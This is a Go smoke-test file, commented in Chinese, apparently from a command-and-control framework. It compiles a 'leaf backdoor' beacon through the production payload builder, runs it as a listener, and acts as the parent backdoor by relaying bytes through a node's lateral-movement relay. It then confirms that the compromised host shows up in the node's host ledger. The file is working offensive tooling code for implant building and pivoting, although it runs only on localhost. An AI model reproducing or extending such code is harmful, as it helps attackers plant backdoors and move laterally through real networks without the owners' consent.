package main

import (
	"context"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"xuantong/sdk/lateral"
	"xuantong/tcpproto"
)

// TestLateralSmokeRealBeacon 是端到端冒烟：真的把后门二进制编出来跑一遍。
//
// 链路：叶子后门（bind 形态，监听） ← 父级字节泵（本测试扮演） → 节点中继端点
// → xt-lateral/v1 → 节点 XTLP 会话处理 → 主机台账。
//
// 覆盖的是单元测试覆盖不到的那一段：两个模块之间的真实字节流、真实的握手时序、
// 真实的进程边界。
func TestLateralSmokeRealBeacon(t *testing.T) {
	// 本测试编译出目标平台的二进制并**直接运行**它。在 Windows 主机上跑
	// `go test` 时，编译产物是 linux/amd64 的 ELF，exec 会报 "not found"
	// （Windows 把 ELF 当成不可执行格式）。这不是产品缺陷：真实部署里节点
	// 跑在 Linux 上，叶子载荷也由节点在本机编译执行，跨平台 exec 不会发生。
	// 端到端链路的跨平台正确性由 Linux 上的 CI 覆盖。
	if runtime.GOOS == "windows" {
		t.Skip("端到端冒烟需要在本机执行编译出的 ELF；Windows 上无法 exec linux/amd64 产物，跳过")
	}
	beaconDir := filepath.Join("beacons", "beacon-tcp")
	if _, err := os.Stat(beaconDir); err != nil {
		t.Skipf("后门模块不在 %s，跳过端到端冒烟", beaconDir)
	}

	led := newLedger()
	lat := newTestLateralLedger(t)
	svc := &service{led: led, lateral: lat}
	psk, err := tcpproto.NewPSK()
	if err != nil {
		t.Fatalf("生成 PSK 失败：%v", err)
	}
	pskHex := hex.EncodeToString(psk)
	biz := &businessConfig{Listen: "127.0.0.1:0", PSK: pskHex}
	ing, err := newIngressServer(led, biz)
	if err != nil {
		t.Fatalf("装配接入服务失败：%v", err)
	}
	relay := newLateralRelay(led, lat, ing, "127.0.0.1")
	if err := relay.start(); err != nil {
		t.Fatalf("启动中继端点失败：%v", err)
	}
	defer func() { _ = relay.close() }()

	// 叶子主机上线时按台账绑定链路（与 main.go 的装配同一份接线：叶子绑定 +
	// 出口 IP 取父级）。
	wireLateralHooks(svc, ing)

	linkID := testLinkID
	linkKey, err := lat.linkKey(linkID)
	if err != nil {
		t.Fatalf("派生 link_key 失败：%v", err)
	}
	relayKey, err := lat.relayKey(linkID)
	if err != nil {
		t.Fatalf("派生 relay_key 失败：%v", err)
	}
	if err := lat.create(&lateralLink{
		linkID: linkID, parentHostID: testEdgeID, transport: "tcp", direction: "bind",
		parentAddr: "127.0.0.1:45500", leafAddr: "127.0.0.1:45500",
		state: lateral.StatePending, depth: 1,
	}); err != nil {
		t.Fatalf("落链路失败：%v", err)
	}

	// 编译叶子后门：走**生产那条路**（节点编译叶子载荷用的就是它）。
	leafAddr := "127.0.0.1:45500"
	leaf := &leafConfig{
		PSK: pskHex,
		Lateral: leafLateralConfig{
			Role:      "leaf",
			LinkID:    linkID,
			LinkKey:   linkKey,
			Transport: "tcp",
			Direction: "bind",
			Address:   leafAddr,
		},
	}
	builder := newPayloadBuilder(builderConfig{BeaconSrc: beaconDir, WorkDir: t.TempDir()}, pskHex, "127.0.0.1:27901")
	built, err := builder.compile(context.Background(), "linux", "amd64", nil, leaf)
	if err != nil {
		t.Fatalf("编译叶子后门失败：%v", err)
	}
	bin := built.path

	// 启动叶子后门：它会监听 leafAddr 等父级拨入。
	beaconProc := exec.Command(bin)
	beaconProc.Dir = t.TempDir()
	logPath := filepath.Join(t.TempDir(), "beacon.log")
	beaconLog, err := os.Create(logPath)
	if err == nil {
		beaconProc.Stdout = beaconLog
		beaconProc.Stderr = beaconLog
	}
	if err := beaconProc.Start(); err != nil {
		t.Fatalf("启动叶子后门失败：%v", err)
	}
	defer func() {
		_ = beaconProc.Process.Kill()
		_, _ = beaconProc.Process.Wait()
	}()

	// 等叶子监听起来。
	// 扮演父级：连中继端点 → 握手 → 拨叶子 → 双向搬字节。
	//
	// 父级要重试：叶子可能还没监听起来（它也在退避重连），两端谁先到谁先来。
	parentCtx, cancelParent := context.WithCancel(context.Background())
	defer cancelParent()
	go func() {
		for parentCtx.Err() == nil {
			if err := runParentRelay(parentCtx, relay.addr(), relayKey, linkID, testEdgeID, testRoute, leafAddr); err != nil {
				t.Logf("父级中继暂不可用，重试：%v", err)
				time.Sleep(300 * time.Millisecond)
				continue
			}
			return
		}
	}()

	// 叶子主机应当出现在台账里，并带横向元数据。
	// 注意：叶子主机的 remote_ip 是父级的出口 IP（不是 lateral:<link_id>）——
	// 本测试里父级没有登记进台账，因此它是后门自报的 "none"，不能靠它找主机；
	// 横向主机用 lateral 元数据识别。
	deadline := time.Now().Add(20 * time.Second)
	found := false
	for time.Now().Before(deadline) {
		hosts := led.listHosts()
		svc.fillLateral(hosts)
		for _, h := range hosts {
			if h.GetLateral() != nil && h.GetLateral().GetLinkId() == linkID {
				found = true
				if strings.HasPrefix(h.GetRemoteIp(), lateralRemotePrefix) {
					t.Fatalf("叶子的出口 IP 不得是内部标识：%q", h.GetRemoteIp())
				}
				if h.GetLateral().GetParentHostId() != testEdgeID {
					t.Fatalf("横向元数据的父级不对：%+v", h.GetLateral())
				}
				if h.GetLateral().GetState() != lateral.StateActive {
					t.Fatalf("横向元数据的状态应当是 active：%+v", h.GetLateral())
				}
				if h.GetAliveTime() == 0 {
					t.Fatal("叶子主机上线时应当写入 alive_time")
				}
			}
		}
		if found {
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	if !found {
		if raw, rerr := os.ReadFile(logPath); rerr == nil {
			t.Logf("叶子后门日志：\n%s", raw)
		}
		t.Fatalf("叶子后门没有经链路接入节点。节点主机列表：%v", led.listHosts())
	}
}

// runParentRelay 扮演父级后门的字节泵：连中继端点、握手、拨叶子、双向 copy。
func runParentRelay(ctx context.Context, relayAddr, relayKey, linkID, edgeID, route, leafAddr string) error {
	conn, err := net.Dial("tcp", relayAddr)
	if err != nil {
		return fmt.Errorf("连接中继端点失败：%w", err)
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(20 * time.Second))
	hello, err := tcpproto.BuildRelayHello(linkID, edgeID, route, relayKey)
	if err != nil {
		return err
	}
	if _, err := io.WriteString(conn, hello); err != nil {
		return err
	}
	buf := make([]byte, 256)
	n, err := conn.Read(buf)
	if err != nil {
		return err
	}
	ready, code, reason, err := tcpproto.ParseRelayReply(string(buf[:n]))
	if err != nil {
		return err
	}
	if !ready {
		return fmt.Errorf("中继端点拒绝：code=%d %s", code, reason)
	}
	_ = conn.SetDeadline(time.Time{})

	leaf, err := net.Dial("tcp", leafAddr)
	if err != nil {
		return fmt.Errorf("拨叶子失败：%w", err)
	}
	defer leaf.Close()

	done := make(chan struct{}, 2)
	go func() { _, _ = io.Copy(leaf, conn); done <- struct{}{} }()
	go func() { _, _ = io.Copy(conn, leaf); done <- struct{}{} }()
	select {
	case <-done:
	case <-ctx.Done():
	}
	return nil
}
